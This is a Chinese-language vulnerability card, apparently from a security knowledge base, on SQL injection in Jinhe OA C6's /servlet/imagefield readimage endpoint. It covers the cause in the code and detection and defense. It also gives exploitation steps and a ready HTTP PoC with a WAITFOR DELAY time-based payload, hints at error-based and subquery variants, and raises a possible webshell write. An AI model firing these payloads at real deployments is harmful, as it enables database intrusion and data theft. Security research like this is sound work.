---
id: web-generic-sqli-jhsoft-imagefield-readimage-concat
title: 金和 OA C6 /servlet/imagefield 的 readimage 分支四参数拼接 SQL：sKeyvalue 闭合单引号后 WAITFOR DELAY 时间盲注
type: scenario
domain: web
path: web/generic/sqli
technique: jhsoft-imagefield-readimage-statement-concat
tags:
- sqli
- mssql
- time-based
- jhsoft
- oa
- servlet
- concatenation
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1154
  verified_at: '2026-12-13T12:12:38+08:00'
  notes: 已对照原文全文与15张截图核对：四个GET参数拼接进readimage的select语句、原生Statement执行、WAITFOR DELAY实测3066ms与截图一致；已按源码截图把execute更正为executeQuery；writeimage分支原文未展开；用友时空同类组件未独立验证
url: /docs/web/generic/sqli/web-generic-sqli-jhsoft-imagefield-readimage-concat/
draft: false
kb_aliases:
- 金和OA imagefield SQL注入
- cn.com.fcsoft.servlet.imagefield
- readimage 注入
- sKeyvalue 时间盲注
- 金和 OA 图片读取接口注入
---

## 一句话结论

金和 OA C6 的 `/jc6/servlet/imagefield` 在 `key=readimage` 时把 `sImgname`、`sTablename`、`sKeyname`、`sKeyvalue` 四个请求参数直接拼进 `select <sImgname> from <sTablename> where <sKeyname>='<sKeyvalue>'`，用原生 `Statement` 执行且无过滤；`sKeyvalue` 闭合单引号后 `;WAITFOR DELAY '0:0:3'--` 即可用时间响应差确认注入（原文实测延迟约 3 秒）。

## 原理

- **入口**：`cn.com.fcsoft.servlet.imagefield` 继承 `HttpServlet`，映射 `/servlet/imagefield`（应用上下文 `/jc6`），`service()` 依次读取 `sTablename`、`sImgname`、`sKeyname`、`sKeyvalue`、`sKeyname1`、`sKeyvalue1`、`key` 并赋给新建的 `imagefield1` 实例同名字段；`imagefield1` 构造函数从 Spring 上下文取 `jdbcTemplate` bean（用于拿 DataSource）。
- **分支**：`if (strKey.equals("readimage")) wd.readimage(res.getOutputStream());`，`key` 参数即分支开关；`key=writeimage` 走另一条写文件分支（原文未展开）。
- **注入点**：`readimage(OutputStream)` 中 `conn = this.jt.getDataSource().getConnection(); stat = conn.createStatement(); String sSql = "select " + this.sImgname + " from " + this.sTablename + " where " + this.sKeyname + "='" + this.sKeyvalue + "'"; rs = stat.executeQuery(sSql);`，执行后用 `rs.getBytes(this.sImgname)` 把结果按 `image/jpeg` 写回响应。
- **为什么注入成立**：SQL 文本由请求参数直接字符串拼接，`createStatement()` 是原生 `Statement` 而非 `PreparedStatement`，占位符参数化完全没有发生；`sKeyvalue` 位于单引号字符串内，闭合后即可追加任意 MSSQL 语句。`sImgname`/`sTablename`/`sKeyname` 位于标识符位置（未加引号），同样可注入子查询或函数表达式。
- **为什么盲注可行**：接口默认把查询结果按图片字节输出，报错不一定回显，但 `WAITFOR DELAY` 会真实挂起数据库连接，HTTP 响应时间随之推迟；分号开启新批次、`--` 注释掉剩余单引号，SQL 语法保持完整。
- **通用组件**：该 servlet 属于 `cn.com.fcsoft` 通用组件，原文指出用友时空同类产品也存在该问题（同一套 `imagefield` 组件被多产品集成）。

## 触发条件

- 目标为集成了 `cn.com.fcsoft.servlet.imagefield` 的金和 OA C6（`/jc6` 上下文，组件位于 `jcs-eform.jar`）或在用友时空等同类产品中确认同一 servlet 存在。
- `/servlet/imagefield` 可访问；原文请求携带 `SL-CE-SUID: 77` 头且未展示登录态，接口鉴权按目标确认。
- 数据库为 MSSQL（原文 PoC 使用 `WAITFOR DELAY`，其他数据库需换对应延时/布尔表达式）。
- `sTablename` 需为实际存在的表名（如内置附件表 `FC_ATTACH`）；`sImgname` 可以是常量 `1`，`sKeyname` 可以是常量 `1`，两者都可直接作为 select 表达式/列参与拼接。

## 利用步骤

1. 基线请求：`key=readimage&sImgname=1&sTablename=FC_ATTACH&sKeyname=1&sKeyvalue=1`，确认返回 200 与附件读取行为的正常响应时间。
2. 注入验证（时间盲注）：`sKeyvalue` 传 `1';WAITFOR DELAY '0:0:3'--`，完整 SQL 变为 `select 1 from FC_ATTACH where 1='1';WAITFOR DELAY '0:0:3'--'`，响应约 3 秒返回即证明注入。
3. 进一步按 MSSQL 语法做布尔/时间盲注逐字符取证；若响应回显数据库异常，也可改用 `convert(int,@@version)` 一类报错注入。
4. 也可尝试从标识符位置注入：`sImgname=(select ...)`、`sTablename=(select ...) t`、`sKeyname` 处拼接子查询，视 SQL 语法与错误回显而定。

## PoC

```http
POST /jc6/servlet/imagefield HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
SL-CE-SUID: 77

key=readimage&sImgname=1&sTablename=FC_ATTACH&sKeyname=1&sKeyvalue=1';WAITFOR DELAY '0:0:3'--
```

响应返回 200，耗时约 3066ms（原文截图），与基线对比即可确认时间盲注成立。

## 变体与关联

- 同产品同组件族的其他端点：[[web-generic-sqli-jhsoft-clobfield-readclob-concat]]（`/servlet/clobfield` 的 `readClob` 分支，同一四参数拼接模式，原文用 `convert(int,@@version)` 报错注入；本卡差异点是 `imagefield` 端点、`readimage` 分支、结果按图片字节输出，故改用时间盲注验证）。
- 同产品其他注入：[[web-generic-sqli-jhsoft-getattout-keyid-union]]、[[web-generic-sqli-jhsoft-homeservice-getuserinfo-getusersex]] 等。
- 变体：`key=writeimage` 分支把可控内容写入服务器文件（原文未展开，需另验证是否可写 webshell）。
- 边界：`sTablename` 必须是合法表名，否则报错中断；若目标非 MSSQL，需替换延时语法（如 MySQL `SLEEP()`、PostgreSQL `pg_sleep()`）。

## 检测与防御

- 检测：`/servlet/imagefield` 请求中 `sKeyvalue`/`sTablename`/`sImgname` 出现单引号、`;`、`--`、`WAITFOR`、`@@version`、`sysobjects` 等特征；响应时间异常变长；`key=readimage` 请求伴随非常规参数长度。
- 防御：四个参数改为 `PreparedStatement` 占位符（表名/列名无法参数化时用严格白名单映射为固定表名）；不再用 `Statement` 拼接 SQL；接口加认证与最小权限数据库账号；错误信息与响应时间脱敏。
